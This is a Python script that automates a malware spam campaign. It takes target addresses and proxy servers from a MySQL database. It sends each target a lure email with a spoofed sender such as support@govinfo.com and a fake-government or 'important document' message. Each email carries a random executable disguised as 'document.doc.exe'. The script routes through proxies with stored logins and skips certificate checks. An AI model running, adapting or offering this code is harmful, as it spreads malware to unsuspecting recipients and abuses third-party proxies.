#!/usr/bin/env python3

"""
for install MySQL for Python

pip install mysql-connector-python

in mysql
SHOW VARIABLES LIKE 'validate_password%';
SET GLOBAL validate_password_policy = 'LOW';
SET GLOBAL validate_password_length = 8;
SET PASSWORD FOR 'root'@'localhost' = PASSWORD('root_password');

MySQL Luks encryption
https://www.percona.com/blog/mysql-encryption-at-rest-part-1-luks/
"""

import sys
import re
import os
import mysql.connector
from datetime import datetime
from threading import Thread
from queue import Queue
import subprocess
import time
import random
import db_init
import nonblock_stdin


# Establishing the connection
db = db_init.db_open()

db_cursor = db.cursor(buffered=True)

db_init.db_init(db_cursor)

cur_script_dir = os.path.dirname(__file__)



exe_files_path = cur_script_dir + "/../../bin_r/"
count_exe_files = 0
min_count_proxy = 2

try:
    for entry in os.listdir(exe_files_path):
        if os.path.isfile(os.path.join(exe_files_path, entry)):
            count_exe_files += 1
except:
    print("In dir \"{}\" not have exe files\n".format(exe_files_path))
    exit(1)

if count_exe_files == 0:
    print("In dir \"{}\" not have exe files\n".format(exe_files_path))
    exit(1)

email_parse_re = re.compile(r"([^@]+)[@](.+)$")

msg_titles = [
    "New document for you", 
    "Download this document", 
    "Document with info"
]

msg_bodys = [
    "Please download this document. Document contained important information for you.", 
    "In this documents info about new government laws. Download and open it."
]

msg_senders = [
    "user@jobs.com", 
    "admin@send-documents.com", 
    "grams@gmail.com", 
    "support@govinfo.com", 
    "service@worldwide-post.com"
]

while True:
    time.sleep(0.150) #wait 150 milliseconds

    #select random proxy
    db_cursor.execute("LOCK TABLE {} READ;".format(db_init.remote_proxy_table_name))
    db_cursor.execute("SELECT * FROM {} ORDER BY RAND() LIMIT {};".format(db_init.remote_proxy_table_name, str(min_count_proxy + 1)))
    proxy = db_cursor.fetchall()
    db_cursor.execute("UNLOCK TABLES;")
    if len(proxy) > min_count_proxy:
        proxy_ip = proxy[0][1]
        proxy_port = proxy[0][6]
    else:
        time.sleep(0.250)
        continue

    #select and delete random email address
    db_cursor.execute("LOCK TABLE {} WRITE;".format(db_init.emailes_table_name))
    db_cursor.execute("START TRANSACTION;")
    #get random email from mailes_table_name
    db_cursor.execute("SELECT * FROM {} ORDER BY id LIMIT 1;".format(db_init.emailes_table_name))
    target_email_address = db_cursor.fetchall()
    if len(target_email_address) > 0:
        #delete email from mailes tables 
        db_cursor.execute("DELETE FROM {} WHERE id = {};".format(db_init.emailes_table_name, target_email_address[0][0]))
        dest_email = target_email_address[0][1]
    else:
        dest_email = None
    db_cursor.execute("COMMIT;")
    db_cursor.execute("UNLOCK TABLES;")


    if dest_email == None:
        time.sleep(0.250)
        continue
    

    m = email_parse_re.match(dest_email)

    if m == None:
        continue

    dest_email_name = m.group(1)
    dest_email_server = m.group(2)
    try:
        program_res = subprocess.run(
            args = [
                "{}/../mailx".format(cur_script_dir),
                "-s", msg_titles[random.randint(0, len(msg_titles) - 1)],
                "-b", msg_bodys[random.randint(0, len(msg_bodys) - 1)],
                "-a", "document.doc.exe:{}".format(exe_files_path + str(random.randint(1, count_exe_files)) + ".exe"),
                "-S", "smtp-security=starttls",
                "-S", "smtp-flag=no-cert-verify",
                "-S", "smtp-read-write-timeout=5",
                "-S", "smtp-connect-timeout=3",
                "-S", "lproxy-server={}".format(proxy_ip),
                "-S", "lproxy-port={}".format(str(proxy_port)),
                "-S", "smtp-from={}".format(msg_senders[random.randint(0, len(msg_senders) - 1)]), #email adress from
                "-S", "smtp-server={}".format(dest_email_server),
                "-S", "smtp-port=25",
                "{}".format(m.string) #dest email adress
            ],
            timeout=5.0
        )
        if program_res.returncode != 0:
            if program_res.returncode == 2: #is not connected to proxy
                if len(proxy) > 0:
                    print("\nproxy {}:{} not worked".format(proxy_ip, proxy_port))
                    sys.stdout.flush()
                    db_cursor.execute("LOCK TABLES {} WRITE, {} WRITE, {} WRITE;".format(db_init.remote_proxy_table_name, db_init.cmd_queue_table_name, db_init.emailes_table_name))
                    db_cursor.execute("START TRANSACTION;")
                    db_cursor.execute("DELETE FROM {} WHERE id = {};".format(db_init.remote_proxy_table_name, str(proxy[0][0])))
                    db_cursor.execute(
                        "INSERT INTO {} (ip, port, added, login, pass, proxy_port) "
                        "VALUES (\"{}\", {}, CURRENT_TIMESTAMP, \"{}\", \"{}\", {});".format(
                            db_init.cmd_queue_table_name, proxy[0][1], str(proxy[0][2]), proxy[0][4], proxy[0][5], str(proxy[0][6])
                        )
                    )
                    db_cursor.execute("INSERT INTO {} (mail) VALUES (\"{}\");".format(db_init.emailes_table_name, dest_email));
                    db_cursor.execute("COMMIT;")
                    db_cursor.execute("UNLOCK TABLES;")
                    print("mail {} saved in base".format(dest_email))
                    sys.stdout.flush()
            else:
                print("\nsmtp server unreacheble ({})".format(dest_email))
                sys.stdout.flush()

    except:
        print("\nmailx not runned")
        sys.stdout.flush()


db.close()
